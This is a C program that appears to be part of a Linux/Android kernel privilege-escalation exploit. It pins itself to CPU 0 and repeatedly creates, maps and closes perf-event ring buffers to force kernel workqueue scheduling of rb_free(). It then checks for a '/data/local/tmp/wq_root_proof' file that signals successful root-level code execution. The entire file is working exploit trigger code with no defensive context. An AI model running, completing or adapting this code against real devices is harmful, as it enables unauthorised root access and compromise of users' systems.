// Trigger schedule_work(&rb->work) on the current CPU's bound system_wq:
// perf_event_open + mmap ring buffer + close/unmap -> rb_free().
#define _GNU_SOURCE
#include <linux/perf_event.h>
#include <sys/syscall.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sched.h>
#include <unistd.h>
#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <stdint.h>
int main(void){
 cpu_set_t set; CPU_ZERO(&set); CPU_SET(0,&set);
 int ar=sched_setaffinity(0,sizeof(set),&set); printf("aff=%d cpu=%d\n",ar,sched_getcpu());
 for(int i=0;i<6;i++){
  struct perf_event_attr a; memset(&a,0,sizeof a); a.type=PERF_TYPE_SOFTWARE; a.size=sizeof a; a.config=PERF_COUNT_SW_CPU_CLOCK; a.disabled=1; a.exclude_user=1; a.exclude_hv=1; a.sample_period=1;
  int fd=(int)syscall(__NR_perf_event_open,&a,getpid(),-1,-1,0);
  if(fd<0){printf("open errno=%d %s\n",errno,strerror(errno));return 1;}
  long pg=sysconf(_SC_PAGESIZE); size_t len=(size_t)pg*9;
  void *b=mmap(0,len,PROT_READ|PROT_WRITE,MAP_SHARED,fd,0);
  if(b==MAP_FAILED){printf("mmap errno=%d\n",errno);close(fd);return 1;}
  ioctl(fd,PERF_EVENT_IOC_ENABLE,0); ioctl(fd,PERF_EVENT_IOC_DISABLE,0);
  munmap(b,len); close(fd);
  for(int j=0;j<5000;j++) sched_yield();
  printf("iter %d fd=%d\n",i,fd);
  if(access("/data/local/tmp/wq_root_proof",F_OK)==0){printf("PROOF APPEARED i=%d\n",i);break;}
 }
 return 0;
}
